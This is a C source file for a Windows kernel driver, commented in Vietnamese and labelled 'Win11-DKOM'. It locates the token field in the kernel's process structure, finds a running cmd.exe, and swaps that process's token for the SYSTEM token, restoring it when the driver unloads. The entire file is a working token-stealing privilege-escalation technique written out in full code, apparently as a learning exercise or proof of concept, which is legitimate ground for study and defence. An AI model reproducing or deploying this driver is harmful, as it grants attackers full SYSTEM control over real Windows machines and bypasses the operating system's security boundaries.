#include <ntifs.h>

NTKERNELAPI UCHAR* PsGetProcessImageFileName(_In_ PEPROCESS Process);

static ULONG     g_TokenOffset = 0; // Offset của trường Token (EX_FAST_REF) trong EPROCESS
static PEPROCESS g_TargetProcess = NULL; // Con trỏ tới tiến trình để nâng quyền lên SYSTEM
static ULONG_PTR g_OriginalTokenValue = 0; // Giá trị gốc của EX_FAST_REF Token (4 bit thấp là RefCnt, 60 bit cao là địa chỉ Token)
static ULONG_PTR g_InjectedTokenValue = 0; // Giá trị EX_FAST_REF Token đã thay
static PACCESS_TOKEN g_SystemTokenObj = NULL; // Con trỏ tới object Token của tiến trình System (PID=4)


// 1. Tìm offset của trường Token (EX_FAST_REF) trong EPROCESS
static ULONG FindTokenOffset(VOID)
{
	// Lấy con trỏ (PEPROCESS) tới tiến trình System (PID=4) để dò offset của Token
    PEPROCESS systemProc = PsInitialSystemProcess;
    if (systemProc == NULL) {
        return 0;
    }

	// Lấy con trỏ (PACCESS_TOKEN) tới Token của tiến trình System
    PACCESS_TOKEN systemToken = PsReferencePrimaryToken(systemProc);
    if (systemToken == NULL) {
        return 0;
    }

    ULONG foundOffset = 0;
    // Quét vùng EPROCESS từ 0x200 đến 0x800 (bội số 8 byte trên x64)
    for (ULONG offset = 0x200; offset < 0x800; offset += sizeof(ULONG_PTR)) {
        ULONG_PTR fieldVal = *(const ULONG_PTR*)((const UCHAR*)systemProc + offset);
        // 4 bit thấp của EX_FAST_REF là RefCnt, xóa đi để so sánh địa chỉ con trỏ Token
        if ((fieldVal & ~0xFULL) == (ULONG_PTR)systemToken) {
            foundOffset = offset;
            break;
        }
    }
	// Giải phóng tham chiếu tới Token của tiến trình System
    PsDereferencePrimaryToken(systemToken);
    return foundOffset;
}

// 2. Tìm tiến trình mục tiêu theo tên
static PEPROCESS FindTargetProcessByName(_In_ PCSTR TargetImageName)
{
    for (ULONG pid = 4; pid < 0x40000; pid += 4) {
        PEPROCESS proc = NULL;
        if (NT_SUCCESS(PsLookupProcessByProcessId((HANDLE)(ULONG_PTR)pid, &proc)) && proc != NULL) {
            const char* imgName = (const char*)PsGetProcessImageFileName(proc);
            if (imgName != NULL && _stricmp(imgName, TargetImageName) == 0) {
                // Chỉ lấy tiến trình chưa thoát
                if (PsGetProcessExitStatus(proc) == STATUS_PENDING) {
                    return proc; // Caller gọi ObDereferenceObject(proc) khi xong
                }
            }
            ObDereferenceObject(proc);
        }
    }
    return NULL;
}

// 3. Khôi phục Token gốc khi gỡ driver 
VOID DriverUnload(_In_ PDRIVER_OBJECT DriverObject)
{
    UNREFERENCED_PARAMETER(DriverObject);

    if (g_TargetProcess != NULL && g_TokenOffset != 0) {
        volatile LONG64* tokenPtr = (volatile LONG64*)((UCHAR*)g_TargetProcess + g_TokenOffset);
        ULONG_PTR injectedPtr = g_InjectedTokenValue & ~0xFULL;

        // Vòng lặp CAS do 4 bit thấp RefCnt của EX_FAST_REF có thể bị kernel thay đổi (0..15) mỗi khi cmd.exe thực thi lệnh (như whoami.exe)
        for (;;) {
            ULONG_PTR curVal = (ULONG_PTR)(*tokenPtr);
			// Nếu giá trị hiện tại không phải là token đã inject, thoát vòng lặp
            if ((curVal & ~0xFULL) != injectedPtr) {
                break;
            }
			// So sánh để khôi phục Token gốc
            if (InterlockedCompareExchange64(
                tokenPtr,
                (LONG64)g_OriginalTokenValue,
                (LONG64)curVal) == (LONG64)curVal)
            {
                // Giải phóng 1 ref ban đầu của PsReferencePrimaryToken + các fast-ref ở 4 bit thấp
                ULONG cachedRefs = (ULONG)(curVal & 0xFULL);
                if (g_SystemTokenObj != NULL) {
					// Giải phóng tham chiếu tới Token của tiến trình System
                    PsDereferencePrimaryToken(g_SystemTokenObj);
					// Giải phóng các fast-ref 
                    for (ULONG i = 0; i < cachedRefs; i++) {
                        ObDereferenceObject(g_SystemTokenObj);
                    }
					g_SystemTokenObj = NULL; // Đặt con trỏ Token System về NULL sau khi giải phóng
                }
                DbgPrintEx(DPFLTR_IHVDRIVER_ID, DPFLTR_INFO_LEVEL,
                    "[Win11-DKOM] Da khoi phuc Token goc cho cmd.exe (PID=%lu).\n",
                    HandleToULong(PsGetProcessId(g_TargetProcess)));
                break;
            }
        }
		// Giải phóng tham chiếu tới tiến trình mục tiêu
        ObDereferenceObject(g_TargetProcess);
        g_TargetProcess = NULL;
    }
}

// 4. DriverEntry
NTSTATUS DriverEntry(
    _In_ PDRIVER_OBJECT DriverObject,
    _In_ PUNICODE_STRING RegistryPath)
{
    UNREFERENCED_PARAMETER(RegistryPath);
    DriverObject->DriverUnload = DriverUnload;

    // Tìm offset Token trong EPROCESS
    g_TokenOffset = FindTokenOffset();
    if (g_TokenOffset == 0) {
        DbgPrintEx(DPFLTR_IHVDRIVER_ID, DPFLTR_ERROR_LEVEL, "[Win11-DKOM] Khong tim thay offset Token trong EPROCESS.\n");
        return STATUS_NOT_FOUND;
    }

    // Lấy PEPROCESS đến target proc
    g_TargetProcess = FindTargetProcessByName("cmd.exe");
    if (g_TargetProcess == NULL) {
        DbgPrintEx(DPFLTR_IHVDRIVER_ID, DPFLTR_ERROR_LEVEL, "[Win11-DKOM] Khong tim thay tien trinh cmd.exe dang chay.\n");
        return STATUS_NOT_FOUND;
    }

    // Lấy System Token 
    g_SystemTokenObj = PsReferencePrimaryToken(PsInitialSystemProcess);
    if (g_SystemTokenObj == NULL) {
        ObDereferenceObject(g_TargetProcess);
        g_TargetProcess = NULL;
        return STATUS_NOT_FOUND;
    }

    volatile LONG64* targetTokenField = (volatile LONG64*)((UCHAR*)g_TargetProcess + g_TokenOffset);

    // Ghi đè System Token (RefCnt = 0) và lấy lại giá trị EX_FAST_REF gốc 
    g_InjectedTokenValue = ((ULONG_PTR)g_SystemTokenObj) & ~0xFULL;
    g_OriginalTokenValue = (ULONG_PTR)InterlockedExchange64(targetTokenField, (LONG64)g_InjectedTokenValue);

    DbgPrintEx(
        DPFLTR_IHVDRIVER_ID,
        DPFLTR_INFO_LEVEL,
        "[Win11-DKOM] Da gan quyen SYSTEM cho cmd.exe (PID=%lu, TokenOffset=0x%X)\n",
        HandleToULong(PsGetProcessId(g_TargetProcess)),
        g_TokenOffset
    );

    return STATUS_SUCCESS;
}
